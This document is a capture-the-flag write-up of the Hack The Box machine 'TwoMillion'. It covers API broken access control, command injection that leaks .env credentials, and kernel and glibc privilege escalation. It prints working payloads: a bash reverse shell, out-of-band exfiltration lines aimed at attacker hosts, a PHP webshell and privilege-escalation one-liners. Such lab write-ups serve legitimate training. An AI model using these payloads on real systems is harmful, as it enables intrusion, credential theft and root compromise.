# TwoMillion — Hack The Box

**OS:** Linux (Ubuntu 22.04)  
**Difficulty:** Easy  
**IP:** 10.129.229.66  
**Category:** Web Exploitation, API Security, Kernel Exploit  
**Skills Tested:** JavaScript deobfuscation, API enumeration, Broken Access Control, Command Injection, Kernel CVE exploitation  

---

## Summary

TwoMillion is an Easy Linux machine themed around a nostalgic recreation of the original HackTheBox website (which required an invite code to register). The attack chain is a masterclass in modern web exploitation: **JavaScript deobfuscation** (ROT13 + base64) to decode an invite code, **REST API enumeration** to discover hidden admin endpoints, **Broken Access Control** (OWASP A01:2021) to escalate a regular user to admin via a PUT request, **OS Command Injection** (OWASP A03:2021) in a VPN generation endpoint, **credential reuse** from a `.env` file for SSH access, and finally a **kernel-level privilege escalation** using either CVE-2023-0386 (OverlayFS) or CVE-2023-4911 (Looney Tunables).

This machine is excellent for OSCP preparation because it covers the full web-to-root pipeline that appears frequently on the exam: enumerate the web app, find a vulnerability to gain a foothold, discover credentials for lateral movement, and exploit a system-level vulnerability for root. Each step requires a different skill set.

**Estimated completion time:** 45–90 minutes  
**OSCP relevance:** High — API enumeration, command injection, and kernel exploits are all OSCP staples.

---

## Attack Chain

```
Nmap Scan
│
├── Port 22 (SSH) — OpenSSH 8.9p1
├── Port 80 (HTTP) — nginx → 2million.htb
│
└── Web Application Exploitation
    │
    ├── 1. Invite Code Discovery
    │   ├── View page source → obfuscated JavaScript
    │   ├── POST /api/v1/invite/how/to/generate → ROT13 response
    │   ├── Decode ROT13 → "POST to /api/v1/invite/generate"
    │   ├── POST /api/v1/invite/generate → base64-encoded code
    │   └── Decode base64 → valid invite code
    │
    ├── 2. Registration & Authentication
    │   ├── Register with invite code
    │   ├── Login → PHPSESSID cookie
    │   └── API endpoint discovery: GET /api/v1
    │
    ├── 3. Broken Access Control → Admin
    │   ├── PUT /api/v1/admin/settings/update {"is_admin":1}
    │   └── Verify: GET /api/v1/admin/auth → true
    │
    ├── 4. Command Injection → Foothold
    │   ├── POST /api/v1/admin/vpn/generate {"username":"test;cat .env;"}
    │   └── Leaked: admin:SuperDuperPass123
    │
    ├── 5. SSH Access → User Flag
    │   └── ssh admin@target (password reuse)
    │
    └── 6. Privilege Escalation → Root
        ├── Option A: CVE-2023-0386 (OverlayFS)
        └── Option B: CVE-2023-4911 (Looney Tunables)
```

---

## Background Knowledge

### JavaScript Obfuscation Techniques

Web applications sometimes "protect" client-side logic through obfuscation. Common techniques include:

| Technique | Description | Reversibility |
|-----------|-------------|---------------|
| **ROT13** | Shift each letter by 13 positions (A↔N, B↔O) | Trivial — apply ROT13 again |
| **Base64** | Binary-to-text encoding (A-Z, a-z, 0-9, +, /) | Trivial — `base64 -d` or `atob()` |
| **Minification** | Remove whitespace, shorten variable names | Use `js-beautify` or browser DevTools |
| **Packing** | `eval(function(p,a,c,k,e,d){...})` — packed code | Replace `eval` with `console.log` |
| **String concatenation** | `'h'+'e'+'l'+'l'+'o'` | Read sequentially or run in console |
| **Character codes** | `String.fromCharCode(72,101,108)` | Run in console |
| **JsFuck** | Only 6 characters: `[]()!+` | Run in console |
| **Control flow flattening** | Switch-case state machine | Deobfuscation tools (synchrony, de4js) |

**Key principle:** Client-side obfuscation is NOT security. If the browser can execute it, the attacker can read it. The only protection that matters is server-side validation and authorization.

### REST API Security — OWASP API Top 10

| Rank | Vulnerability | Description | This Machine |
|------|--------------|-------------|--------------|
| API1 | Broken Object Level Authorization (BOLA) | Access other users' objects by changing IDs | — |
| API2 | Broken Authentication | Weak auth mechanisms | Weak invite system |
| API3 | Broken Object Property Level Authorization | Expose/modify object properties | **is_admin field** |
| API4 | Unrestricted Resource Consumption | No rate limiting | — |
| API5 | Broken Function Level Authorization (BFLA) | Access admin functions as regular user | **Admin endpoints** |
| API6 | Unrestricted Access to Sensitive Business Flows | Automate sensitive operations | VPN generation |
| API7 | Server Side Request Forgery | Server makes requests to attacker-controlled URLs | — |
| API8 | Security Misconfiguration | Default settings, verbose errors | API listing exposed |
| API9 | Improper Inventory Management | Outdated/unpatched API versions | — |
| API10 | Unsafe Consumption of APIs | Trust third-party API data | — |

This machine primarily demonstrates **API3** (modifying `is_admin` property), **API5** (accessing admin VPN generation), and **API8** (the full API listing is exposed to any authenticated user).

### Command Injection — Techniques and Bypass

Command injection occurs when user input is passed to a system shell without sanitization. Shell metacharacters that enable injection:

| Character | Usage | Example |
|-----------|-------|---------|
| `;` | Command separator | `cmd1; cmd2` |
| `&&` | AND — cmd2 runs only if cmd1 succeeds | `cmd1 && cmd2` |
| `\|\|` | OR — cmd2 runs only if cmd1 fails | `cmd1 \|\| cmd2` |
| `` ` `` | Command substitution (backticks) | `` cmd1 `cmd2` `` |
| `$()` | Command substitution (modern) | `cmd1 $(cmd2)` |
| `\|` | Pipe — cmd1 output feeds cmd2 | `cmd1 \| cmd2` |
| `\n` | Newline — starts new command | `cmd1\ncmd2` |
| `>` | Redirect output to file | `cmd > /tmp/out` |

**Blind injection** (when you don't see output):
```bash
# Time-based detection
; sleep 10;
# Out-of-band via DNS
; nslookup $(whoami).attacker.com;
# Out-of-band via HTTP
; curl http://attacker/$(whoami);
# Write to accessible file
; id > /var/www/html/proof.txt;
```

**Common filter bypasses:**
```bash
# Space filters — use $IFS or {cmd,arg}
cat${IFS}/etc/passwd
{cat,/etc/passwd}

# Keyword filters — use variable expansion
c$()at /etc/passwd
ca\t /etc/passwd
```

---

## Enumeration

### Port Scan

```bash
nmap -sC -sV -Pn 10.129.229.66
```

Expected output:
```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.1
|   ssh-hostkey:
|     256 3eea454bc5d16d6fe2d4d13b0a3da94f (ECDSA)
|_    256 64cc75de4ae6a5b473eb3f1bcfb4e394 (ED25519)
80/tcp open  http    nginx
|_http-title: Did not follow redirect to http://2million.htb/
```

Analysis:
- **Port 22** — OpenSSH 8.9p1 on Ubuntu. Too new for known SSH exploits
- **Port 80** — nginx reverse proxy redirecting to `2million.htb` (virtual host required)
- **No other ports** — The attack surface is limited to the web application

### Virtual Host Setup

```bash
echo "10.129.229.66 2million.htb" | sudo tee -a /etc/hosts
```

### Web Enumeration

```bash
# Directory brute force
gobuster dir -u http://2million.htb -w /usr/share/seclists/Discovery/Web-Content/common.txt -t 50

# Or with ffuf
ffuf -u http://2million.htb/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,301,302
```

Interesting findings:
- `/invite` — Invite code registration page
- `/login` — Login form
- `/register` — Registration form (requires invite code)
- `/api` — API root
- `/api/v1` — API version 1 listing

---

## Step 1 — Invite Code Discovery (JavaScript Deobfuscation)

Browsing to `http://2million.htb/invite` shows a page requesting an invite code. Examining the page source reveals a reference to an obfuscated JavaScript file.

### Discovering the API Endpoint

```bash
curl -X POST http://2million.htb/api/v1/invite/how/to/generate
```

Response:
```json
{
  "0": 200,
  "success": 1,
  "data": {
    "data": "Va beqre gb trarengr gur vaivgr pbqr, znxr n CBFG erdhrfg gb /ncv/i1/vaivgr/trarengr",
    "enctype": "ROT13"
  }
}
```

The `enctype` tells us this is ROT13 encoded. Decoding:

```bash
echo "Va beqre gb trarengr gur vaivgr pbqr, znxr n CBFG erdhrfg gb /ncv/i1/vaivgr/trarengr" | tr 'A-Za-z' 'N-ZA-Mn-za-m'
```

Result: `In order to generate the invite code, make a POST request to /api/v1/invite/generate`

### How ROT13 Works

ROT13 is a simple Caesar cipher that shifts each letter by 13 positions:
```
A B C D E F G H I J K L M N O P Q R S T U V W X Y Z
↓ ↓ ↓ ↓ ↓ ↓ ↓ ↓ ↓ ↓ ↓ ↓ ↓ ↓ ↓ ↓ ↓ ↓ ↓ ↓ ↓ ↓ ↓ ↓ ↓ ↓
N O P Q R S T U V W X Y Z A B C D E F G H I J K L M
```

Since the alphabet has 26 letters and 26/2 = 13, applying ROT13 twice gives back the original text. This makes it trivially reversible.

### Generating the Invite Code

```bash
curl -X POST http://2million.htb/api/v1/invite/generate
```

Response:
```json
{
  "0": 200,
  "success": 1,
  "data": {
    "code": "SFRMWE0tMTIzNDU2Nzg5MA==",
    "format": "encoded"
  }
}
```

Decode the base64:
```bash
echo "SFRMWE0tMTIzNDU2Nzg5MA==" | base64 -d
# → HTLXM-1234567890  (example — actual code varies)
```

---

## Step 2 — Registration and Authentication

1. Navigate to `http://2million.htb/invite`
2. Enter the decoded invite code
3. Register a new account (any username/email/password)
4. Login at `http://2million.htb/login`

### Capturing the Session Cookie

After login, extract the PHPSESSID from the browser:

```javascript
// In browser console (F12 → Console)
document.cookie
// → "PHPSESSID=abc123def456..."
```

Or capture it with curl:

```bash
# Login and capture the cookie
curl -s -c cookies.txt -X POST http://2million.htb/api/v1/user/login \
  -H "Content-Type: application/json" \
  -d '{"email":"test@test.com","password":"test123"}'

# Use the cookie in subsequent requests
curl -s -b cookies.txt http://2million.htb/api/v1
```

---

## Step 3 — API Enumeration

```bash
curl -s http://2million.htb/api/v1 \
  -b "PHPSESSID=YOUR_SESSION_ID" | python3 -m json.tool
```

Response (formatted):
```json
{
  "v1": {
    "user": {
      "GET": {
        "/api/v1": "Route List",
        "/api/v1/invite/how/to/generate": "Instructions for invite code",
        "/api/v1/invite/generate": "Generate invite code",
        "/api/v1/invite/verify": "Verify invite code",
        "/api/v1/user/auth": "Check if authenticated",
        "/api/v1/user/vpn/generate": "Generate VPN for user",
        "/api/v1/user/vpn/regenerate": "Regenerate VPN for user",
        "/api/v1/user/vpn/download": "Download OVPN file"
      },
      "POST": {
        "/api/v1/user/register": "Register a new user",
        "/api/v1/user/login": "Login with existing user"
      }
    },
    "admin": {
      "GET": {
        "/api/v1/admin/auth": "Check if admin"
      },
      "POST": {
        "/api/v1/admin/vpn/generate": "Generate VPN for specific user"
      },
      "PUT": {
        "/api/v1/admin/settings/update": "Update admin settings"
      }
    }
  }
}
```

**Critical finding:** The API listing is exposed to ALL authenticated users, including the admin-only endpoints. This is **API8: Security Misconfiguration** — the API documentation should be restricted.

The interesting endpoints:
| Method | Endpoint | Why It Matters |
|--------|----------|---------------|
| GET | `/api/v1/admin/auth` | Check admin status — useful for verification |
| POST | `/api/v1/admin/vpn/generate` | Admin-only VPN generation — potential injection |
| PUT | `/api/v1/admin/settings/update` | Settings update — potential privilege escalation |

---

## Step 4 — Broken Access Control → Admin Escalation

### The Vulnerability (OWASP A01:2021)

The PUT endpoint `/api/v1/admin/settings/update` does not properly verify the caller's role. It checks that the user is **authenticated** but not that they are an **admin**. This is the distinction between **authentication** (who are you?) and **authorization** (what are you allowed to do?).

```bash
curl -s -X PUT http://2million.htb/api/v1/admin/settings/update \
  -b "PHPSESSID=YOUR_SESSION_ID" \
  -H "Content-Type: application/json" \
  -d '{"email":"your_registered_email@test.com","is_admin":1}'
```

Response:
```json
{"id":14,"username":"testuser","is_admin":1}
```

### Verification

```bash
curl -s http://2million.htb/api/v1/admin/auth \
  -b "PHPSESSID=YOUR_SESSION_ID"
```

Response:
```json
{"message":true}
```

### Why This Works

The backend code likely does something like:
```php
// VULNERABLE CODE
function updateSettings($request) {
    if (!isAuthenticated()) {           // ← Only checks authentication
        return error("Not authenticated");
    }
    $user = getUser($request->email);
    $user->is_admin = $request->is_admin;  // ← Directly sets from user input!
    $user->save();
}

// SECURE CODE would be:
function updateSettings($request) {
    if (!isAuthenticated()) return error("Not authenticated");
    if (!isAdmin()) return error("Not authorized");     // ← Check role
    // AND never accept is_admin from user input (mass assignment protection)
}
```

This vulnerability combines two API security issues:
1. **BFLA (API5)** — A regular user can call admin-only endpoints
2. **Mass Assignment (API3)** — The `is_admin` property can be modified through the API

### Mass Assignment Prevention

Mass assignment vulnerabilities occur when an API blindly accepts all user-supplied fields. Prevention methods by framework:

| Framework | Protection |
|-----------|-----------|
| **Laravel** | `$fillable` / `$guarded` on models |
| **Django** | `fields` / `exclude` on serializers |
| **Express** | Input validation middleware (joi, express-validator) |
| **Rails** | `strong_parameters` — `params.require(:user).permit(:name, :email)` |
| **Spring** | `@JsonIgnore` on sensitive fields |

---

## Step 5 — Command Injection → Foothold

Now with admin privileges, the VPN generation endpoint is accessible:

```bash
curl -s -X POST http://2million.htb/api/v1/admin/vpn/generate \
  -b "PHPSESSID=YOUR_SESSION_ID" \
  -H "Content-Type: application/json" \
  -d '{"username":"test;id;"}'
```

Response includes:
```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

This confirms **OS Command Injection**. The `username` parameter is passed directly to a shell command.

### Reading the .env File

```bash
curl -s -X POST http://2million.htb/api/v1/admin/vpn/generate \
  -b "PHPSESSID=YOUR_SESSION_ID" \
  -H "Content-Type: application/json" \
  -d '{"username":"test;cat /var/www/html/.env;"}'
```

Response includes:
```
DB_HOST=127.0.0.1
DB_DATABASE=htb_prod
DB_USERNAME=admin
DB_PASSWORD=SuperDuperPass123
```

### How the Injection Works

The backend likely constructs:
```bash
# Original intent:
ovpn_generate --user 'test'

# After injection with username "test;cat /var/www/html/.env;":
ovpn_generate --user 'test;cat /var/www/html/.env;'
# The shell interprets this as three commands:
# 1. ovpn_generate --user 'test  (fails, but that's fine)
# 2. cat /var/www/html/.env       (reads the secret file!)
# 3. '                            (empty, ignored)
```

### Understanding .env Files

`.env` files are configuration files used by most modern frameworks to store environment-specific settings. They typically contain:
- Database credentials (host, name, username, password)
- API keys (Stripe, SendGrid, AWS)
- Application secrets (encryption keys, JWT secrets)
- Third-party service credentials
- Debug/environment flags

**Common locations:**
| Framework | .env Location |
|-----------|---------------|
| Laravel | `/var/www/html/.env` |
| Node.js/Express | `/var/www/app/.env` |
| Django | `/opt/app/.env` |
| Ruby on Rails | `/var/www/app/.env` |
| Flask | `/opt/app/.env` |
| Next.js | `.env.local`, `.env.production` |

**Why .env files are dangerous when exposed:** They contain plaintext secrets that often provide access to databases, cloud services, payment processors, and other sensitive systems. Many data breaches started with an exposed `.env` file.

### Getting a Reverse Shell (Alternative to .env Reading)

```bash
# Start listener on attacker
nc -lvnp 4444

# Trigger reverse shell via command injection
curl -s -X POST http://2million.htb/api/v1/admin/vpn/generate \
  -b "PHPSESSID=YOUR_SESSION_ID" \
  -H "Content-Type: application/json" \
  -d '{"username":"test;bash -c \"bash -i >& /dev/tcp/KALI_IP/4444 0>&1\";"}'
```

---

## Step 6 — SSH Access (User Flag)

The .env credentials work for SSH (credential reuse):

```bash
ssh admin@10.129.229.66
# Password: SuperDuperPass123
```

```bash
whoami
# admin

cat ~/user.txt
# <user flag>
```

### Post-Access Enumeration

Always perform thorough enumeration after gaining user access:

```bash
# System info
uname -a
cat /etc/os-release
# Linux 2million 5.15.70-051570-generic #202209231339 SMP Fri Sep 23 13:45:37 UTC 2022 x86_64

# Check for mail (this machine has a critical hint here)
cat /var/mail/admin

# Sudo privileges
sudo -l
# (probably nothing useful)

# SUID binaries
find / -perm -4000 -type f 2>/dev/null

# Writable directories
find / -writable -type d 2>/dev/null

# Cron jobs
cat /etc/crontab
ls -la /etc/cron.*

# Running processes
ps aux

# Network connections
ss -tlnp

# Installed packages of interest
dpkg -l | grep -i 'kernel\|overlay\|glibc\|libc6'

# Kernel version (critical for this machine)
uname -r
# 5.15.70-051570-generic

# GLIBC version (critical for alternative privesc)
ldd --version
# ldd (Ubuntu GLIBC 2.35-0ubuntu3.1) 2.35
```

### The Mail Hint

```bash
cat /var/mail/admin
```

The email from a system administrator mentions a recent OS vulnerability related to OverlayFS. This is the hint pointing toward CVE-2023-0386.

---

## Step 7 — Privilege Escalation

### Method 1: CVE-2023-0386 — OverlayFS Kernel Exploit

#### What is OverlayFS?

OverlayFS is a union filesystem in the Linux kernel that layers multiple directories on top of each other. It's widely used in:
- **Docker/containers** — Each image layer is overlaid on the previous one
- **LiveCD/LiveUSB** — Read-only base with writable overlay for user changes
- **snap/flatpak** — Application sandboxing

```
┌─────────────────────────┐
│      Merged View        │  ← What the user sees
├─────────────────────────┤
│    Upper Layer (rw)     │  ← Writable modifications
├─────────────────────────┤
│    Lower Layer (ro)     │  ← Read-only base
└─────────────────────────┘
```

#### How CVE-2023-0386 Works

**Affected:** Linux kernel < 6.2 with OverlayFS support (CONFIG_OVERLAY_FS)  
**CVSS:** 7.8 (High)

The vulnerability is a **SUID capability bypass via FUSE + OverlayFS**:

1. The attacker creates a FUSE (Filesystem in Userspace) filesystem
2. On this FUSE filesystem, they create a file with the SUID bit set and owned by root
3. They create an OverlayFS mount with the FUSE filesystem as the lower layer
4. When OverlayFS copies the file to the upper layer (copy-up operation), it preserves the SUID bit and root ownership
5. The copied file in the upper layer is now a SUID-root binary on the real filesystem
6. Executing it gives root privileges

The core bug: OverlayFS did not properly check that the calling user namespace had the right to set SUID bits during copy-up. The fix added proper capability checks.

#### Exploitation Steps

**On the attacker machine (Kali):**

```bash
# Clone the exploit
git clone https://github.com/Markakd/CVE-2023-0386
cd CVE-2023-0386

# Compile
make

# Host files for transfer
python3 -m http.server 8080
```

**On the target machine:**

```bash
cd /tmp

# Download exploit files
wget http://KALI_IP:8080/fuse.c
wget http://KALI_IP:8080/exp.c
wget http://KALI_IP:8080/getshell.c
wget http://KALI_IP:8080/Makefile

# Compile on target
make

# Create the OverlayFS directory structure
mkdir -p ovlcap/lower

# Terminal 1: Start the FUSE filesystem
./fuse ./ovlcap/lower ./gc &

# Wait for FUSE to initialize
sleep 2

# Terminal 2: Trigger the exploit
./exp

# Should get root shell
whoami
# root

cat /root/root.txt
```

### Method 2: CVE-2023-4911 — Looney Tunables (Alternative)

#### What is Looney Tunables?

**Affected:** glibc 2.34 to 2.39 (this machine runs glibc 2.35)  
**CVSS:** 7.8 (High)  
**Discoverer:** Qualys Research Team

The vulnerability is a **buffer overflow in the glibc dynamic linker (ld.so)** triggered by the `GLIBC_TUNABLES` environment variable.

#### How It Works

1. The dynamic linker (`ld-linux-x86-64.so.2` / `ld.so`) processes the `GLIBC_TUNABLES` environment variable during program startup
2. The parsing code has a buffer overflow when processing specially crafted tunable strings
3. By carefully constructing the `GLIBC_TUNABLES` value, an attacker can overwrite memory in the dynamic linker
4. This overwrites the `__libc_enable_secure` flag, which controls whether SUID protections are enforced
5. With this flag disabled, a SUID program (like `su`) can be manipulated to load attacker-controlled shared libraries
6. The loaded library executes arbitrary code as root

```
Normal flow:
  SUID binary → ld.so checks __libc_enable_secure → drops privileges → safe

Exploited flow:
  GLIBC_TUNABLES overflow → __libc_enable_secure = 0 → SUID binary runs with full privileges → attacker library loaded → root
```

#### Exploitation Steps

```bash
# Check glibc version (must be 2.34–2.39)
ldd --version
# ldd (Ubuntu GLIBC 2.35-0ubuntu3.1) 2.35  ← VULNERABLE

# On Kali
git clone https://github.com/leesh3288/CVE-2023-4911
cd CVE-2023-4911

# Generate shellcode payload
python3 gen_payload.py

# Compile exploit
gcc exp.c -o exp2

# Transfer to target
python3 -m http.server 8080
```

```bash
# On target
wget http://KALI_IP:8080/exp2
chmod +x exp2
./exp2
# → root shell!
```

### Kernel Exploit Methodology (General)

For any Linux privilege escalation, follow this workflow:

```
1. Identify kernel/library versions
   ├── uname -r                    # Kernel version
   ├── ldd --version               # glibc version
   ├── cat /etc/os-release         # OS version
   └── dpkg -l | grep linux-image  # Installed kernel packages

2. Search for exploits
   ├── searchsploit "linux kernel 5.15"
   ├── searchsploit "ubuntu 22.04"
   ├── Google: "kernel 5.15 privilege escalation CVE"
   └── linpeas.sh (automated enumeration)

3. Cross-reference with known CVEs
   ├── CVE-2023-0386 — OverlayFS (kernel < 6.2)
   ├── CVE-2023-4911 — Looney Tunables (glibc 2.34-2.39)
   ├── CVE-2023-2640 — GameOverlay (Ubuntu-specific OverlayFS)
   ├── CVE-2022-0847 — DirtyPipe (kernel 5.8-5.16.11)
   ├── CVE-2021-4034 — PwnKit (polkit)
   └── CVE-2021-3156 — Baron Samedit (sudo < 1.9.5p2)

4. Compile and transfer
   ├── Compile on attacker machine (matching architecture)
   ├── python3 -m http.server 8080
   ├── wget on target to /tmp
   └── chmod +x and execute

5. Verify root
   ├── whoami → root
   ├── id → uid=0(root)
   └── cat /root/root.txt
```

---

## Flags

| Flag | Location | Method |
|------|----------|--------|
| user.txt | `/home/admin/user.txt` | Command Injection → .env creds → SSH |
| root.txt | `/root/root.txt` | CVE-2023-0386 or CVE-2023-4911 |

---

## Tools Used

| Tool | Purpose | Category |
|------|---------|----------|
| `nmap` | Port scanning, service detection | Enumeration |
| `gobuster` / `ffuf` | Directory brute force | Web Enumeration |
| `curl` | API interaction, command injection | Exploitation |
| `base64` | Decode invite code | Crypto |
| `tr` (ROT13) | Decode obfuscated text | Crypto |
| `python3 -m http.server` | File transfer to target | Lateral Movement |
| `wget` | Download exploit files | File Transfer |
| `make` / `gcc` | Compile kernel exploits | Exploitation |
| `ssh` | Remote access with creds | Access |

---

## CVEs

| CVE | Service | Description | CVSS |
|-----|---------|-------------|------|
| CVE-2023-0386 | Linux Kernel (OverlayFS) | SUID capability bypass via FUSE + OverlayFS copy-up | 7.8 |
| CVE-2023-4911 | glibc (ld.so) | Buffer overflow in GLIBC_TUNABLES processing | 7.8 |

---

## Alternative Approaches

### Foothold Alternatives
- **Direct reverse shell** via command injection instead of reading .env
- **Webshell creation** via command injection: `; echo '<?php system($_GET["cmd"]); ?>' > /var/www/html/shell.php ;`
- **SSH key injection** via command injection: write attacker's public key to `~/.ssh/authorized_keys`

### Privilege Escalation Alternatives
- **CVE-2023-2640 / CVE-2023-32629** — GameOverlay (Ubuntu-specific OverlayFS variant, one-liner): `unshare -rm sh -c "mkdir l u w m && cp /u*/b*/p]3 l/; setcap cap_setuid+eip l/python3; mount -t overlay overlay -o rw,lowerdir=l,upperdir=u,workdir=w m && touch m/*; u/python3 -c 'import os;os.setuid(0);os.system(\"bash\")'"`
- **CVE-2021-4034** — PwnKit (if polkit is installed and version < 0.120)
- **LinPEAS** — automated enumeration may find additional paths

---

## Defense Recommendations

### Web Application
1. **Never expose API listings** — Remove or restrict `/api/v1` route discovery to admin users
2. **Server-side authorization** — Every admin endpoint must verify the caller's role, not just authentication
3. **Mass assignment protection** — Use allowlists for modifiable fields; never accept `is_admin` from user input
4. **Input sanitization for shell commands** — Never pass user input to `exec()`, `system()`, or backticks. Use parameterized commands or dedicated libraries
5. **Rotate invite codes** — Use one-time tokens, not replayable codes

### Environment Security
6. **Protect .env files** — Restrict filesystem permissions (`chmod 600`), never commit to git, use a secrets manager in production
7. **Credential isolation** — Database credentials should not be reused for SSH or other services
8. **Check /var/mail** — Ensure sensitive system communications are not accessible to unprivileged users

### System Security
9. **Kernel patching** — Keep the kernel updated. CVE-2023-0386 and CVE-2023-4911 have been patched since mid-2023
10. **Disable OverlayFS for unprivileged users** — `sysctl -w kernel.unprivileged_userns_clone=0` (prevents the user namespace creation needed for the exploit)
11. **glibc updates** — Ensure glibc is patched. `GLIBC_TUNABLES` can be filtered in security-sensitive environments

---

## MITRE ATT&CK Mapping

| Technique ID | Technique | Phase | This Machine |
|-------------|-----------|-------|--------------|
| T1595.002 | Active Scanning: Vulnerability Scanning | Reconnaissance | Nmap scan |
| T1190 | Exploit Public-Facing Application | Initial Access | Command Injection in API |
| T1059.004 | Command and Scripting Interpreter: Unix Shell | Execution | Shell command via `;` injection |
| T1552.001 | Unsecured Credentials: Credentials In Files | Credential Access | .env file with DB password |
| T1078.001 | Valid Accounts: Default Accounts | Persistence | admin:SuperDuperPass123 reuse |
| T1021.004 | Remote Services: SSH | Lateral Movement | SSH with reused credentials |
| T1548.001 | Abuse Elevation Control: Setuid and Setgid | Privilege Escalation | OverlayFS SUID bypass |
| T1068 | Exploitation for Privilege Escalation | Privilege Escalation | CVE-2023-0386 / CVE-2023-4911 |

---

## Key Takeaways

1. **JavaScript Deobfuscation** — Client-side "security" through obfuscation is not security at all. ROT13, base64, and obfuscated JS can always be reversed. The lesson: never trust client-side protections for access control

2. **API Enumeration** — Always enumerate API endpoints after authentication. The `/api/v1` listing exposed the entire attack surface. Tools like Burp Suite, Postman, and curl are essential for API testing

3. **Broken Access Control (OWASP A01:2021)** — The #1 web security risk. The server checked authentication but not authorization. Every privileged operation must verify the caller's role server-side. Mass assignment (accepting `is_admin` from user input) is a related and equally dangerous vulnerability

4. **Command Injection (OWASP A03:2021)** — Never pass user input to shell commands. The semicolon (`;`) is the most basic injection character, but `&&`, `||`, backticks, and `$()` all work. Use parameterized APIs, input validation, and avoid shell execution entirely

5. **`.env` Files** — Always check for `.env` files in web application directories. They contain database credentials, API keys, and application secrets. The credentials are frequently reused for SSH or other services

6. **Check /var/mail/** — After gaining user access, always check for mail. It often contains hints (as in this machine), password resets, or administrative communications about vulnerabilities

7. **Kernel Exploits** — `uname -r` for kernel version, `ldd --version` for glibc. Cross-reference with known CVEs. OverlayFS (CVE-2023-0386) and Looney Tunables (CVE-2023-4911) are common on modern Ubuntu systems. Always have both exploit paths ready

8. **Multi-Stage Chains** — Real-world compromises involve multiple steps. This machine's 7-step chain (deobfuscate → register → enumerate → escalate → inject → SSH → kernel exploit) mirrors realistic attack scenarios

---

## References

- OWASP API Security Top 10: https://owasp.org/API-Security/
- OWASP Broken Access Control: https://owasp.org/Top10/A01_2021-Broken_Access_Control/
- CVE-2023-0386 (OverlayFS): https://nvd.nist.gov/vuln/detail/CVE-2023-0386
- CVE-2023-4911 (Looney Tunables): https://nvd.nist.gov/vuln/detail/CVE-2023-4911
- Qualys Looney Tunables Advisory: https://www.qualys.com/2023/10/03/cve-2023-4911/looney-tunables.txt
- HackTricks Command Injection: https://book.hacktricks.wiki/en/pentesting-web/command-injection.html
- PayloadsAllTheThings Command Injection: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection
